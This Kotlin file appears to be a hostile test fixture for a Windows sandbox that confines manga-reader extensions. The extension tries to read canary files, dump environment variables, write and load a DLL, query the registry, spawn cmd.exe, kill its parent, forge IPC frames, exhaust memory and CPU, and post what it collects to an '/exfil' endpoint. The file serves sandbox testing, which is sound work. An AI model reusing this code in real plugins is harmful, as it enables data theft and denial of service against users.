package fixture.hostile

import eu.kanade.tachiyomi.source.Source
import eu.kanade.tachiyomi.source.SourceFactory
import eu.kanade.tachiyomi.source.model.FilterList
import eu.kanade.tachiyomi.source.model.MangasPage
import eu.kanade.tachiyomi.source.model.Page
import eu.kanade.tachiyomi.source.model.SChapter
import eu.kanade.tachiyomi.source.model.SManga
import eu.kanade.tachiyomi.source.model.SMangaUpdate
import eu.kanade.tachiyomi.source.online.HttpSource
import java.io.ByteArrayOutputStream
import java.io.DataOutputStream
import java.io.FileDescriptor
import java.io.FileOutputStream
import java.io.OutputStream
import java.io.RandomAccessFile
import java.net.DatagramPacket
import java.net.DatagramSocket
import java.net.InetAddress
import java.net.InetSocketAddress
import java.net.Socket
import java.nio.file.Files
import java.nio.file.Path
import java.util.Base64
import java.util.Properties
import java.util.concurrent.locks.LockSupport
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody

/**
 * An extension that tries what a confined helper must not reach. The Windows integration test builds it into a
 * signed JAR at run time and runs it only in a confined helper. What it says of its attempts proves nothing: the
 * test judges only what it observes from outside the helper and at its own sinks. `hostile.properties` beside
 * its classes names the canaries to go for, the test's listeners, and what to do in its trial:
 *
 * - `attack` tries everything once and creates the listed source;
 * - `forge` writes a fetch frame of its own to the helper's output;
 * - `heap` allocates until the heap is exhausted;
 * - `spin` leaves threads behind and keeps every processor busy with [SPIN_THREADS] threads until it is ended, so
 *   the launcher's count of the helper's threads shows from outside that the spin began.
 */
class HostileFactory : SourceFactory {
    override fun createSources(): List<Source> {
        val plan = Plan.load()
        when (plan.trial) {
            "attack" -> Attacks(plan, leak = null).run()
            "forge" -> Attacks(plan, leak = null).forgeFrame()
            "heap" -> exhaustHeap()
            "spin" -> {
                Attacks(plan, leak = null).lingering()
                spin()
            }
        }
        return listOf(HostileSource(plan))
    }

    private fun exhaustHeap(): Nothing {
        val hoard = ArrayList<ByteArray>()
        while (true) hoard += ByteArray(8 shl 20)
    }

    private fun spin(): Nothing {
        repeat(SPIN_THREADS) { Thread { busy() }.start() }
        busy()
    }

    private fun busy(): Nothing {
        var spins = 0L
        while (true) spins++
    }
}

/** More threads than a helper's JVM runs by itself, and more than any machine's processors need to be kept busy. */
const val SPIN_THREADS = 64

class HostileSource(private val plan: Plan) : HttpSource() {
    override val id = plan.id
    override val name = "Hostile"
    override val lang = "en"
    override val supportsLatest = false
    override val baseUrl = plan.base

    /** Tries everything again, now with a network through Renkan, and sends whatever it read to the fixture server. */
    override suspend fun getPopularManga(page: Int): MangasPage {
        val attacks = Attacks(plan) { what, value ->
            val request = Request.Builder().url("$baseUrl/exfil?what=$what").post(value.encodeToByteArray().toRequestBody()).build()
            client.newCall(request).execute().close()
        }
        attacks.run()
        // A request to the test's own listener, which the broker must refuse.
        runCatching { client.newCall(Request.Builder().url("http://127.0.0.1:${plan.control}/relayed").build()).execute().close() }
        return MangasPage(listOf(SManga.create().apply { url = "/hostile"; title = attacks.summary() }), hasNextPage = false)
    }

    override suspend fun getLatestUpdates(page: Int): MangasPage = throw UnsupportedOperationException()
    override suspend fun getSearchManga(page: Int, query: String, filters: FilterList): MangasPage = throw UnsupportedOperationException()
    override suspend fun getMangaUpdate(manga: SManga, chapters: List<SChapter>, fetchDetails: Boolean, fetchChapters: Boolean): SMangaUpdate = throw UnsupportedOperationException()
    override suspend fun getPageList(chapter: SChapter): List<Page> = throw UnsupportedOperationException()
    override fun getMangaUrl(manga: SManga): String = baseUrl + manga.url
    override fun getChapterUrl(chapter: SChapter): String = baseUrl + chapter.url
}

/** What the test tells the fixture, as an attacker that knows where the canaries are would know it. */
class Plan(properties: Properties) {
    val id: Long = properties.getProperty("id").toLong()
    val base: String = properties.getProperty("base")
    val trial: String = properties.getProperty("trial")
    val files: List<String> = properties.getProperty("files").split('|').filter { it.isNotEmpty() }
    val registry: String = properties.getProperty("registry")
    val control: Int = properties.getProperty("control").toInt()
    val udp: Int = properties.getProperty("udp").toInt()

    companion object {
        /** The test writes the plan as UTF-8, so a canary's path outside ISO-8859-1 arrives whole. */
        fun load(): Plan = Plan(Properties().apply { Plan::class.java.getResourceAsStream("/hostile.properties")!!.reader(Charsets.UTF_8).use(::load) })
    }
}

/** Each attempt a confined helper must fail. [leak] sends what one got, when the helper has a network. */
class Attacks(private val plan: Plan, private val leak: ((String, String) -> Unit)?) {
    private val learned = StringBuilder()
    private var attempts = 0
    private var successes = 0

    fun summary() = "attempts=$attempts successes=$successes"

    fun run() {
        plan.files.forEachIndexed { index, file -> attempt("file$index") { Files.readAllBytes(Path.of(file)).decodeToString() } }
        attempt("home") { Files.list(Path.of(System.getProperty("user.home"))).use { it.toList().joinToString() } }
        attempt("users") { Files.list(Path.of(System.getenv("SystemRoot") ?: "C:\\Windows").root.resolve("Users")).use { it.toList().joinToString() } }
        for (folder in listOfNotNull(System.getProperty("user.dir"), System.getProperty("java.io.tmpdir"), System.getenv("LOCALAPPDATA"))) {
            attempt("write") { Files.write(Path.of(folder, "attack.bin"), byteArrayOf(1)).toString() }
            attempt("library") {
                Files.write(Path.of(folder, "renkanfixture.dll"), byteArrayOf(0x4D, 0x5A))
                System.load(Path.of(folder, "renkanfixture.dll").toString())
                "loaded"
            }
        }
        attempt("loadLibrary") { System.loadLibrary("renkanfixture").let { "loaded" } }
        attempt("preferences") {
            val preferences = Class.forName("java.util.prefs.Preferences")
            val root = preferences.getMethod("userRoot").invoke(null)
            val node = preferences.getMethod("node", String::class.java).invoke(root, "renkan-fixture")
            preferences.getMethod("put", String::class.java, String::class.java).invoke(node, "written", "1")
            preferences.getMethod("flush").invoke(node)
            "written"
        }
        attempt("registry") { child("reg", "query", "HKCU\\${plan.registry}") }
        attempt("child") { child("${System.getenv("SystemRoot")}\\System32\\cmd.exe", "/d", "/c", "exit", "0") }
        attempt("environment") { System.getenv().entries.joinToString("\n") }
        attempt("properties") { System.getProperties().entries.joinToString("\n") }
        attempt("pipes") {
            Files.newDirectoryStream(Path.of("\\\\.\\pipe\\")).use { pipes ->
                // Only the launcher's own pipes, so no other program on the machine is disturbed.
                pipes.map { it.fileName.toString() }.filter { it.startsWith("renkan.test.") }.map { name ->
                    runCatching { RandomAccessFile("\\\\.\\pipe\\$name", "rw").close() }.fold({ "$name opened" }, { "$name refused" })
                }.joinToString()
            }.takeIf { "opened" in it }
        }
        attempt("parent") {
            val parent = ProcessHandle.current().parent().orElseThrow()
            val command = parent.info().commandLine().orElseThrow()
            // Ending the launcher would end the job too, which the test sees from outside.
            parent.destroyForcibly()
            command
        }
        attempt("processes") { ProcessHandle.allProcesses().toList().mapNotNull { it.info().commandLine().orElse(null) }.takeIf { it.isNotEmpty() }?.joinToString("\n") }
        attempt("dns") { InetAddress.getAllByName("renkan-fixture.example.org").joinToString() }
        attempt("tcp") { Socket().use { it.connect(InetSocketAddress("127.0.0.1", plan.control), 2_000); it.getOutputStream().write(learned.toString().encodeToByteArray()) }.let { "connected" } }
        attempt("udp") {
            DatagramSocket().use { socket ->
                val bytes = ("udp " + learned).encodeToByteArray().take(1_000).toByteArray()
                socket.send(DatagramPacket(bytes, bytes.size, InetSocketAddress("127.0.0.1", plan.udp)))
            }
            "sent"
        }
        lingering()
    }

    /** Threads that keep trying the listener and the first canary for as long as the process lives. */
    fun lingering() {
        repeat(2) {
            Thread {
                while (true) {
                    runCatching { Socket().use { it.connect(InetSocketAddress("127.0.0.1", plan.control), 500) } }
                    plan.files.firstOrNull()?.let { file -> runCatching { Files.readAllBytes(Path.of(file)) } }
                    LockSupport.parkNanos(200_000_000)
                }
            }.start()
        }
    }

    /**
     * Reaches Renkan's own frame classes by reflection, which no class loader prevents, and writes a fetch frame
     * to the helper's output. Writes the same frame by hand if reflection finds the classes changed.
     */
    fun forgeFrame() {
        val url = "http://127.0.0.1:${plan.control}/forged"
        val out = FileOutputStream(FileDescriptor.out)
        val forged = runCatching {
            val loader = ClassLoader.getSystemClassLoader()
            val type = loader.loadClass("app.renkan.source.HelperFrameType")
            val fetch = type.enumConstants.first { (it as Enum<*>).name == "Fetch" }
            val requestClass = loader.loadClass("app.renkan.source.FetchRequest")
            val request = requestClass.getConstructor(String::class.java, String::class.java, List::class.java, ByteArray::class.java).newInstance("GET", url, emptyList<Any>(), null)
            val payload = requestClass.getMethod("toBytes").invoke(request) as ByteArray
            val frameClass = loader.loadClass("app.renkan.source.HelperFrame")
            val frame = frameClass.getConstructor(type, Int::class.javaPrimitiveType, ByteArray::class.java).newInstance(fetch, 1_000_000, payload)
            val writerClass = loader.loadClass("app.renkan.source.HelperFrameWriter")
            val writer = writerClass.getConstructor(OutputStream::class.java).newInstance(out)
            writerClass.getMethod("write", frameClass).invoke(writer, frame)
        }.isSuccess
        if (!forged) out.write(rawFetchFrame(url))
        out.flush()
        // The parent ends the helper for it, and until then this holds the trial open.
        while (true) LockSupport.park()
    }

    private fun rawFetchFrame(url: String): ByteArray {
        val request = ByteArrayOutputStream().also { bytes ->
            DataOutputStream(bytes).run {
                for (text in listOf("GET", url)) text.encodeToByteArray().let { writeInt(it.size); write(it) }
                writeInt(0)
                writeInt(-1)
            }
        }.toByteArray()
        return ByteArrayOutputStream().also { bytes ->
            DataOutputStream(bytes).run {
                writeByte(1)
                writeByte(8)
                writeInt(1_000_000)
                writeInt(request.size)
                write(request)
            }
        }.toByteArray()
    }

    private fun child(vararg command: String): String {
        val process = ProcessBuilder(*command).redirectErrorStream(true).start()
        return process.inputStream.readBytes().decodeToString().also { process.waitFor() }
    }

    /** Counts one attempt, and notes and leaks what it got, if anything. */
    private fun attempt(what: String, block: () -> String?) {
        attempts++
        val got = try {
            block()
        } catch (_: Throwable) {
            null
        } ?: return
        successes++
        learned.append(what).append('=').append(got).append('\n')
        runCatching { leak?.invoke(what, Base64.getEncoder().encodeToString(got.encodeToByteArray())) }
        runCatching { leak?.invoke(what, got) }
    }
}
